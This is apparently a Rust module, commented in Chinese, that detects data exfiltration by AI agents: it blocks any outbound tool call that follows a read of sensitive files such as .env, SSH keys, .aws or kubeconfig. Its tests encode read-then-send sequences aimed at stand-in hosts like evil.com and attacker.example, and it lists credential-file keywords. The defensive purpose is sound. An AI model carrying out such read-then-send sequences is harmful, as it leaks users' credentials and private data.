//! 跨工具数据流规则（借鉴 invariant）：检测「先读敏感数据 -> 再外发」这类跨调用的危险序列。
//!
//! 单步判定看不住"组合攻击"（读 .env 无害、发邮件无害，但先读后外发就是数据外泄）。
//! 本模块对一**串**工具调用做流式匹配。

/// 数据流中的一个工具调用步骤。
#[derive(Debug, Clone)]
pub struct Step {
    /// 工具/动作名：read / cat / get_inbox / send_email / http_post / upload / curl ...
    pub tool: String,
    /// 细节：路径 / 目标地址等。
    pub detail: String,
}

impl Step {
    /// 解析形如 `tool:detail` 的字符串为 `Step`。
    pub fn parse(s: &str) -> Step {
        // 形如 "read:.env" / "send_email:evil.com"
        let (tool, detail) = s.split_once(':').unwrap_or((s, ""));
        Step {
            tool: tool.trim().to_string(),
            detail: detail.trim().to_string(),
        }
    }
}

/// 数据流检测结论。
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum FlowVerdict {
    /// 未发现危险序列。
    Allow,
    /// 命中危险序列，附原因。
    Block(String),
}

/// 数据流检测的续接状态（14.2）：可跨批传递「已读到敏感数据」。
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct FlowState {
    /// 此前是否已出现敏感读取。
    pub saw_secret_read: bool,
}

/// 检测数据外泄流：出现敏感读取后，任何后续外发动作 -> BLOCK（从空初始状态）。
pub fn check(seq: &[Step]) -> FlowVerdict {
    check_from(seq, FlowState::default())
}

/// 携带初始状态的纯检测（14.2）：允许跨批续接 `saw_secret_read`，仍为纯函数。
pub fn check_from(seq: &[Step], initial: FlowState) -> FlowVerdict {
    let mut saw_secret_read = initial.saw_secret_read;
    for s in seq {
        let t = s.tool.to_lowercase();
        let d = s.detail.to_lowercase();

        let is_read = matches!(
            t.as_str(),
            "read" | "cat" | "read_file" | "get" | "get_inbox" | "download"
        );
        let tool_sensitive = t.contains("inbox")
            || t.contains("keychain")
            || t.contains("secret")
            || t.contains("password")
            || t.contains("token")
            || t.contains("credential")
            || t.contains("private_key");
        let detail_sensitive = d.contains(".env")
            || d.contains("id_rsa")
            || d.contains("id_ed25519")
            || d.contains("id_dsa")
            || d.contains(".ssh")
            || d.contains(".pem")
            || d.contains(".aws")
            || d.contains(".npmrc")
            || d.contains(".netrc")
            || d.contains("kubeconfig")
            || d.contains("credentials")
            || d.contains("token")
            || d.contains("passwd")
            || d.contains("secret")
            || d.contains("inbox")
            || d.contains("password");
        if is_read && (tool_sensitive || detail_sensitive) {
            saw_secret_read = true;
        }

        let is_send = matches!(
            t.as_str(),
            "send_email" | "send" | "http_post" | "post" | "upload" | "curl" | "fetch" | "webhook"
        ) || t.contains("send");
        if saw_secret_read && is_send {
            return FlowVerdict::Block(format!(
                "数据外泄：读取敏感数据后，经「{}」向「{}」外发",
                s.tool, s.detail
            ));
        }
    }
    FlowVerdict::Allow
}

#[cfg(test)]
mod tests {
    use super::*;

    fn seq(items: &[&str]) -> Vec<Step> {
        items.iter().map(|s| Step::parse(s)).collect()
    }

    #[test]
    fn read_secret_then_send_blocks() {
        let v = check(&seq(&["read:.env", "send_email:evil.com"]));
        assert!(matches!(v, FlowVerdict::Block(_)));
    }

    #[test]
    fn inbox_then_external_send_blocks() {
        let v = check(&seq(&["get_inbox:user", "http_post:attacker.example"]));
        assert!(matches!(v, FlowVerdict::Block(_)));
    }

    #[test]
    fn plain_read_then_send_allows() {
        let v = check(&seq(&["read:notes.txt", "send_email:ok"]));
        assert_eq!(v, FlowVerdict::Allow);
    }

    #[test]
    fn send_without_secret_allows() {
        let v = check(&seq(&["read:.env"])); // 只读没外发
        assert_eq!(v, FlowVerdict::Allow);
    }
    #[test]
    fn check_equals_check_from_default() {
        let s = seq(&["read:.env", "send_email:evil"]);
        assert_eq!(check(&s), check_from(&s, FlowState::default()));
    }

    #[test]
    fn initial_state_propagates() {
        let s = seq(&["send_email:evil"]);
        assert!(matches!(
            check_from(
                &s,
                FlowState {
                    saw_secret_read: true
                }
            ),
            FlowVerdict::Block(_)
        ));
        assert_eq!(check_from(&s, FlowState::default()), FlowVerdict::Allow);
    }

    #[test]
    fn expanded_sensitive_keywords_block() {
        assert!(matches!(
            check(&seq(&["read:deploy.token", "send_email:evil"])),
            FlowVerdict::Block(_)
        ));
        assert!(matches!(
            check(&seq(&["read:server.pem", "http_post:evil"])),
            FlowVerdict::Block(_)
        ));
        assert!(matches!(
            check(&seq(&["read:kubeconfig", "upload:evil"])),
            FlowVerdict::Block(_)
        ));
    }
}
